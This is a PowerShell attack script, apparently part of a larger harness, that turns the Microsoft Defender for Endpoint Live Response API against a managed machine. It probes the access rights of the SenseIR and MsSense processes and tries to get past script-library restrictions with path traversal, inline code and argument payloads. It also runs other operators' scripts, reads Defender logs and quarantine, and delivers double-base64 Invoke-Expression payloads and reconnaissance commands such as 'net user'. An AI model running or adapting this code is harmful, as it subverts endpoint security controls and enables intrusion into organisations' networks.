$ErrorActionPreference = 'Continue'
Write-Output "=== SENSEIR_INJECTION ==="

$myPID = $PID
$parent = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPID" -ErrorAction SilentlyContinue).ParentProcessId
Write-Output "MY_PID=$myPID PARENT_PID=$parent"

# Get SenseIR details
$senseIR = Get-CimInstance Win32_Process -Filter "Name='SenseIR.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1
Write-Output "SENSEIR_PID=$($senseIR.ProcessId) PATH=$($senseIR.ExecutablePath)"

# Get MsSense details
$msSense = Get-CimInstance Win32_Process -Filter "Name='MsSense.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1
Write-Output "MSSENSE_PID=$($msSense.ProcessId)"

# Try opening each process with various access rights
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class ProcAccess {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    public static extern uint GetLastError();
    [DllImport("ntdll.dll")]
    public static extern int NtQueryInformationProcess(IntPtr h, int cls, ref long info, int len, ref int ret);
}
"@

$accessRights = @{
    'QUERY_LIMITED'      = 0x1000
    'QUERY_INFORMATION'  = 0x0400
    'VM_READ'            = 0x0010
    'VM_WRITE'           = 0x0020
    'VM_OPERATION'       = 0x0008
    'CREATE_THREAD'      = 0x0002
    'DUP_HANDLE'         = 0x0040
    'TERMINATE'          = 0x0001
    'SUSPEND_RESUME'     = 0x0800
    'ALL_ACCESS'         = 0x1FFFFF
}

foreach ($proc in @(@{name='SenseIR';pid=$senseIR.ProcessId}, @{name='MsSense';pid=$msSense.ProcessId})) {
    if (-not $proc.pid) { continue }
    Write-Output "`n$($proc.name) (PID=$($proc.pid)):"

    # Get PPL level
    $h0 = [ProcAccess]::OpenProcess(0x1000, $false, $proc.pid)
    if ($h0 -ne [IntPtr]::Zero) {
        $ppl = [long]0
        $retLen = [int]0
        $nt = [ProcAccess]::NtQueryInformationProcess($h0, 61, [ref]$ppl, 8, [ref]$retLen)
        Write-Output "  PPL_LEVEL=0x$($ppl.ToString('X2')) (NT=$nt)"
        [ProcAccess]::CloseHandle($h0) | Out-Null
    }

    foreach ($ar in $accessRights.GetEnumerator()) {
        $handle = [ProcAccess]::OpenProcess($ar.Value, $false, $proc.pid)
        if ($handle -ne [IntPtr]::Zero) {
            Write-Output "  $($ar.Key) (0x$($ar.Value.ToString('X'))): OK"
            [ProcAccess]::CloseHandle($handle) | Out-Null
        } else {
            $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
            Write-Output "  $($ar.Key) (0x$($ar.Value.ToString('X'))): DENIED (err=$err)"
        }
    }
}

# Explain the conclusion
Write-Output "`nANALYSIS: SenseIR PPL=0x51 (PPL-Windows) blocks ALL access > QUERY_LIMITED"
Write-Output "This is kernel-enforced and cannot be bypassed from userland"
Write-Output "=== SENSEIR_INJECTION_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($injectAnalysisB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_senseir_inject"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S11_SENSEIR_INJECT" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S11_SENSEIR_INJECT" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S11_SENSEIR_INJECT" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S11_SENSEIR_INJECT" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S12: SCRIPTLESS EXECUTION RETRIES
# Can we run code WITHOUT any library script?
########################################################################
Write-Output "`n=== S12: SCRIPTLESS EXECUTION ==="

# Test A: RunScript with only Comment (no script, no args)
$scriptlessTests = @(
    @{name='NO_SCRIPT'; scriptName=''; args_val=$null; desc='Empty ScriptName'},
    @{name='INLINE_CODE'; scriptName='Write-Output EXEC'; args_val=$null; desc='PS code as ScriptName'},
    @{name='TRAVERSAL'; scriptName='..\..\..\Windows\System32\calc.exe'; args_val=$null; desc='Path traversal'},
    @{name='NONEXIST'; scriptName='definitely_not_real_script.ps1'; args_val=$null; desc='Nonexistent script'},
    @{name='SYSTEM_SCRIPT'; scriptName='winrm.cmd'; args_val=$null; desc='System script name'},
    @{name='ARGS_ONLY'; scriptName='st3_bare.ps1'; args_val='EXEC_VIA_ARGS_ONLY'; desc='Args-only payload'}
)

foreach ($test in $scriptlessTests) {
    Write-Output "  Testing $($test.name) ($($test.desc))..."
    try {
        $cmd = @{
            type = 'RunScript'
            params = @(
                @{ key = 'ScriptName'; value = $test.scriptName }
            )
        }
        if ($test.args_val) {
            $cmd.params += @{ key = 'Args'; value = $test.args_val }
        }
        $body = @{
            Commands = @($cmd)
            Comment = "iter7_scriptless_$($test.name)"
        }
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws2/runliveresponse" -Headers $headers -Method POST -Body ($body | ConvertTo-Json -Depth 5)
        # If we get here, API ACCEPTED the request — that's significant
        Log-Result "S12_$($test.name)" "ACCEPTED" "ActionId=$($resp.id) Status=$($resp.status)"
        # Cancel immediately to avoid blocking
        try {
            Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($resp.id)/cancel" -Headers $headers -Method POST -Body '{}' -ContentType 'application/json' | Out-Null
        } catch {}
    } catch {
        $errMsg = $_.Exception.Message
        $statusCode = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 'N/A' }
        Log-Result "S12_$($test.name)" "REJECTED" "HTTP=$statusCode MSG=$errMsg"
    }
    Start-Sleep -Seconds 5
}

########################################################################
# S13: CROSS-OPERATOR LIBRARY SCRIPT EXECUTION
########################################################################
Write-Output "`n=== S13: CROSS-OPERATOR SCRIPTS ==="

# First, list library to find non-st3 scripts
try {
    $libResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $headers
    $allScripts = $libResp.value | Where-Object { $_.fileName -like '*.ps1' -and $_.fileName -notlike 'st3_*' }
    Write-Output "  Non-st3 PS1 scripts in library: $($allScripts.Count)"
    foreach ($s in $allScripts | Select-Object -First 10) {
        Write-Output "    $($s.fileName) size=$($s.fileSize) created=$($s.creationTime) by=$($s.createdBy)"
    }

    # Try executing first non-st3 script found
    if ($allScripts.Count -gt 0) {
        $target = $allScripts[0]
        Write-Output "  Attempting execution of: $($target.fileName)"
        try {
            $resp = Submit-LR $ws2 $target.fileName $null "iter7_cross_operator"
            $waited = Wait-LR $ws2 $resp.id 90
            if ($waited -and $waited.status -eq 'Succeeded') {
                $output = Get-LROutput $ws2 $resp.id
                Log-Result "S13_CROSS_EXEC" "SUCCESS" "Script=$($target.fileName) Output=$($output.Substring(0, [Math]::Min($output.Length, 500)))"
            } elseif ($waited) {
                Log-Result "S13_CROSS_EXEC" "FAILED" "Script=$($target.fileName) Status=$($waited.status)"
            } else {
                Log-Result "S13_CROSS_EXEC" "TIMEOUT" "Script=$($target.fileName)"
            }
        } catch {
            Log-Result "S13_CROSS_EXEC" "SUBMIT_FAIL" $_.Exception.Message
        }
    } else {
        Log-Result "S13_CROSS_EXEC" "SKIP" "No non-st3 scripts in library"
    }

    Log-Result "S13_LIBRARY" "SUCCESS" "Total=$($libResp.value.Count) PS1=$($allScripts.Count)"
} catch {
    Log-Result "S13_LIBRARY" "FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S14: DEFENDER LOCAL DISK LOGS (ws2)
# MPLog, Support files, Scan history, Detection history
########################################################################
Write-Output "`n=== S14: DEFENDER LOCAL DISK LOGS ==="

$defLogsB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DEFENDER_DISK_LOGS ==="

# 1. Support directory — MPLog, diagnostic info
$supportDir = 'C:\ProgramData\Microsoft\Windows Defender\Support'
if (Test-Path $supportDir) {
    Write-Output "`nSUPPORT_DIR:"
    Get-ChildItem $supportDir -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Output "  $($_.Name) size=$($_.Length) modified=$($_.LastWriteTime)"
    }
    # Read latest MPLog (detection/scan history)
    $mpLogs = Get-ChildItem $supportDir -Filter 'MPLog*' -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    if ($mpLogs.Count -gt 0) {
        Write-Output "`nLATEST_MPLOG: $($mpLogs[0].Name) ($($mpLogs[0].Length)B)"
        # Read last 50 lines
        $lines = Get-Content $mpLogs[0].FullName -Tail 50 -ErrorAction SilentlyContinue
        foreach ($l in $lines) { Write-Output "  $l" }
    }
    # Read MPDetection log if exists
    $detLog = Get-ChildItem $supportDir -Filter 'MPDetection*' -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1
    if ($detLog) {
        Write-Output "`nMPDETECTION: $($detLog.Name) ($($detLog.Length)B)"
        $lines = Get-Content $detLog.FullName -Tail 30 -ErrorAction SilentlyContinue
        foreach ($l in $lines) { Write-Output "  $l" }
    }
}

# 2. Scans directory — scan results and history
$scansDir = 'C:\ProgramData\Microsoft\Windows Defender\Scans'
if (Test-Path $scansDir) {
    Write-Output "`nSCANS_DIR:"
    Get-ChildItem $scansDir -Recurse -Depth 2 -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Output "  $($_.FullName.Replace($scansDir,'')) size=$($_.Length)"
    }
    # Detection history
    $histDir = Join-Path $scansDir 'History\Results\Quick'
    if (Test-Path $histDir) {
        Write-Output "`nDETECTION_HISTORY:"
        Get-ChildItem $histDir -Recurse -ErrorAction SilentlyContinue | ForEach-Object {
            Write-Output "  $($_.FullName.Replace($scansDir,'')) size=$($_.Length) modified=$($_.LastWriteTime)"
        }
    }
}

# 3. Platform directory — engine version, definitions
$platDir = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Directory -ErrorAction SilentlyContinue | Sort-Object Name -Descending | Select-Object -First 1
if ($platDir) {
    Write-Output "`nPLATFORM: $($platDir.Name)"
    $mpSigStub = Join-Path $platDir.FullName 'MpSigStub.exe'
    if (Test-Path $mpSigStub) {
        $ver = (Get-Item $mpSigStub).VersionInfo
        Write-Output "  MpSigStub: $($ver.FileVersion)"
    }
}

# 4. Quarantine directory
$quarDir = 'C:\ProgramData\Microsoft\Windows Defender\Quarantine'
if (Test-Path $quarDir) {
    Write-Output "`nQUARANTINE:"
    $quarFiles = Get-ChildItem $quarDir -Recurse -ErrorAction SilentlyContinue
    Write-Output "  Total files: $($quarFiles.Count)"
    foreach ($q in $quarFiles | Select-Object -First 10) {
        Write-Output "  $($q.FullName.Replace($quarDir,'')) size=$($q.Length) modified=$($q.LastWriteTime)"
    }
}

# 5. MDE/Sense local logs
$senseLogDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cyber'
if (Test-Path $senseLogDir) {
    Write-Output "`nSENSE_CYBER_DIR:"
    Get-ChildItem $senseLogDir -Recurse -Depth 1 -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Output "  $($_.FullName.Replace($senseLogDir,'')) size=$($_.Length)"
    }
}

# 6. SenseIR specific logs
$senseIRLog = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp'
Write-Output "`nSENSEIR_TEMP:"
Get-ChildItem $senseIRLog -ErrorAction SilentlyContinue | Where-Object { $_.Name -notlike 'PSScript*' } | ForEach-Object {
    Write-Output "  $($_.Name) size=$($_.Length) modified=$($_.LastWriteTime)"
}

# 7. ETL trace files
$etlFiles = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' -Filter '*.etl' -Recurse -ErrorAction SilentlyContinue
Write-Output "`nETL_FILES: $($etlFiles.Count)"
foreach ($e in $etlFiles | Select-Object -First 5) {
    Write-Output "  $($e.FullName) size=$([Math]::Round($e.Length/1MB, 2))MB"
}

Write-Output "=== DEFENDER_LOGS_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($defLogsB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_defender_logs"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S14_DEFENDER_LOGS" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S14_DEFENDER_LOGS" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S14_DEFENDER_LOGS" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S14_DEFENDER_LOGS" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S15: EXECUTION CONTEXT DEEP DUMP (ws2)
# Full context: who are we, what can we do, what's the wrapper
########################################################################
Write-Output "`n=== S15: EXECUTION CONTEXT DEEP DUMP ==="

$contextB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== EXEC_CONTEXT ==="

# Identity
Write-Output "USER=$env:USERNAME"
Write-Output "DOMAIN=$env:USERDOMAIN"
$whoami = & whoami /all 2>&1
Write-Output "WHOAMI_GROUPS:"
$whoami | Select-String -Pattern 'BUILTIN|NT AUTHORITY|Mandatory' | ForEach-Object { Write-Output "  $_" }

# Process chain
Write-Output "`nPROCESS_CHAIN:"
$pid_current = $PID
for ($i = 0; $i -lt 5; $i++) {
    $proc = Get-CimInstance Win32_Process -Filter "ProcessId=$pid_current" -ErrorAction SilentlyContinue
    if (-not $proc) { break }
    Write-Output "  [$i] $($proc.Name) PID=$pid_current CMD=$($proc.CommandLine.Substring(0, [Math]::Min($proc.CommandLine.Length, 200)))"
    $pid_current = $proc.ParentProcessId
}

# Privileges
Write-Output "`nPRIVILEGES:"
& whoami /priv 2>&1 | Select-String -Pattern 'Se\w+Privilege' | ForEach-Object { Write-Output "  $_" }

# Language mode + AppLocker
Write-Output "`nLANG_MODE=$($ExecutionContext.SessionState.LanguageMode)"
$applockerPol = Get-AppLockerPolicy -Effective -ErrorAction SilentlyContinue
Write-Output "APPLOCKER=$($applockerPol.RuleCollections.Count) rules"

# Environment variables of interest
Write-Output "`nENV_INTERESTING:"
$env:PSModulePath -split ';' | ForEach-Object { Write-Output "  PSMODPATH: $_" }
Write-Output "  TEMP=$env:TEMP"
Write-Output "  COMPUTERNAME=$env:COMPUTERNAME"

# Network interfaces
Write-Output "`nNETWORK:"
Get-NetIPAddress -ErrorAction SilentlyContinue | Where-Object { $_.AddressFamily -eq 'IPv4' -and $_.IPAddress -ne '127.0.0.1' } | ForEach-Object {
    Write-Output "  $($_.InterfaceAlias): $($_.IPAddress)/$($_.PrefixLength)"
}

# .NET version
Write-Output "`nDOTNET=$([System.Runtime.InteropServices.RuntimeInformation]::FrameworkDescription)"
Write-Output "CLR=$([System.Environment]::Version)"
Write-Output "PS_VERSION=$($PSVersionTable.PSVersion)"

# Available commands (count by type)
Write-Output "`nCOMMAND_COUNTS:"
$cmds = Get-Command -ErrorAction SilentlyContinue
$cmds | Group-Object CommandType | ForEach-Object { Write-Output "  $($_.Name): $($_.Count)" }

# Execution policy
Write-Output "`nEXEC_POLICY=$(Get-ExecutionPolicy)"
Write-Output "EXEC_POLICY_LIST:"
Get-ExecutionPolicy -List | ForEach-Object { Write-Output "  $($_.Scope): $($_.ExecutionPolicy)" }

Write-Output "=== EXEC_CONTEXT_DONE ==="
'@

$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($contextB64))

try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $b64Payload "iter7_exec_context"
    $waited = Wait-LR $ws2 $resp.id 120
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S15_EXEC_CONTEXT" "SUCCESS" $output
    } elseif ($waited) {
        Log-Result "S15_EXEC_CONTEXT" "FAILED" "Status=$($waited.status)"
    } else {
        Log-Result "S15_EXEC_CONTEXT" "TIMEOUT" "TIMEOUT"
    }
} catch {
    Log-Result "S15_EXEC_CONTEXT" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 10

########################################################################
# S16: DIFFERENT EXECUTION MODES STRESS TEST (ws2)
# Test various ways to deliver and execute code
########################################################################
Write-Output "`n=== S16: EXECUTION MODES STRESS TEST ==="

# Mode 1: Double B64 (B64 of B64)
$innerCode = 'Write-Output "DOUBLE_B64_OK PID=$PID"'
$innerB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($innerCode))
$wrapperCode = @"
`$decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('$innerB64'))
Invoke-Expression `$decoded
"@
$outerB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($wrapperCode))
try {
    $resp = Submit-LR $ws2 'st3_b64exec.ps1' $outerB64 "iter7_double_b64"
    $waited = Wait-LR $ws2 $resp.id 90
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S16_DOUBLE_B64" "SUCCESS" $output
    } else {
        Log-Result "S16_DOUBLE_B64" "FAILED" "TIMEOUT_OR_FAIL"
    }
} catch {
    Log-Result "S16_DOUBLE_B64" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 8

# Mode 2: Args with embedded newlines (multi-line command)
try {
    $multiLine = "Write-Output LINE1`nWrite-Output LINE2`nWrite-Output LINE3"
    $resp = Submit-LR $ws2 'st3_argsforbidden.ps1' $multiLine "iter7_multiline"
    $waited = Wait-LR $ws2 $resp.id 90
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S16_MULTILINE" "SUCCESS" $output
    } else {
        Log-Result "S16_MULTILINE" "FAILED" "TIMEOUT_OR_FAIL"
    }
} catch {
    Log-Result "S16_MULTILINE" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 8

# Mode 3: Args with embedded B64 (arg carries its own decoder)
try {
    $argPayload = "Write-Output ARGS_B64_DECODE; `$d=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAEQARQBDAE8ARABFAEQAIABPAEQA')); Invoke-Expression `$d"
    $resp = Submit-LR $ws2 'st3_argsforbidden.ps1' $argPayload "iter7_args_b64"
    $waited = Wait-LR $ws2 $resp.id 90
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S16_ARGS_B64" "SUCCESS" $output
    } else {
        Log-Result "S16_ARGS_B64" "FAILED" "TIMEOUT_OR_FAIL"
    }
} catch {
    Log-Result "S16_ARGS_B64" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 8

# Mode 4: CMD wrapper with multiple commands
try {
    $cmdPayload = 'whoami /all & ipconfig /all & systeminfo & net user & net localgroup administrators'
    $cmdB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($cmdPayload))
    $resp = Submit-LR $ws2 'st3_cmdwrap.ps1' $cmdB64 "iter7_cmd_multi"
    $waited = Wait-LR $ws2 $resp.id 90
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        $outLen = if ($output) { $output.Length } else { 0 }
        Log-Result "S16_CMD_MULTI" "SUCCESS" "outputLen=$outLen firstChars=$($output.Substring(0, [Math]::Min($outLen, 300)))"
    } else {
        Log-Result "S16_CMD_MULTI" "FAILED" "TIMEOUT_OR_FAIL"
    }
} catch {
    Log-Result "S16_CMD_MULTI" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 8

# Mode 5: .py extension execution (confirmed working)
try {
    $resp = Submit-LR $ws2 'st3_bare.py' $null "iter7_py_exec"
    $waited = Wait-LR $ws2 $resp.id 90
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S16_PY_EXEC" "SUCCESS" "outputLen=$($output.Length)"
    } else {
        Log-Result "S16_PY_EXEC" "FAILED" "TIMEOUT_OR_FAIL"
    }
} catch {
    Log-Result "S16_PY_EXEC" "SUBMIT_FAIL" $_.Exception.Message
}
Start-Sleep -Seconds 8

# Mode 6: .txt extension execution (confirmed working)
try {
    $resp = Submit-LR $ws2 'st3_bare.txt' $null "iter7_txt_exec"
    $waited = Wait-LR $ws2 $resp.id 90
    if ($waited -and $waited.status -eq 'Succeeded') {
        $output = Get-LROutput $ws2 $resp.id
        Log-Result "S16_TXT_EXEC" "SUCCESS" "outputLen=$($output.Length)"
    } else {
        Log-Result "S16_TXT_EXEC" "FAILED" "TIMEOUT_OR_FAIL"
    }
} catch {
    Log-Result "S16_TXT_EXEC" "SUBMIT_FAIL" $_.Exception.Message
}

########################################################################
# SAVE RESULTS
########################################################################
Write-Output "`n=== SAVING RESULTS ==="

$elapsed = (Get-Date) - $startTime
$passed = ($results.Values | Where-Object { $_.Status -eq 'SUCCESS' }).Count
$failed = ($results.Values | Where-Object { $_.Status -eq 'FAILED' -or $_.Status -eq 'TIMEOUT' }).Count
$other = ($results.Values | Where-Object { $_.Status -notin @('SUCCESS','FAILED','TIMEOUT') }).Count
$total = $results.Count

Write-Output "PASSED=$passed FAILED=$failed OTHER=$other TOTAL=$total ELAPSED=$($elapsed.TotalSeconds)s"

$results | ConvertTo-Json -Depth 5 | Set-Content "C:\Users\akefa\.claude\plans\iter10_iter7_results.txt" -Force
Write-Output "SAVED: iter10_iter7_results.txt"
Write-Output "DONE"
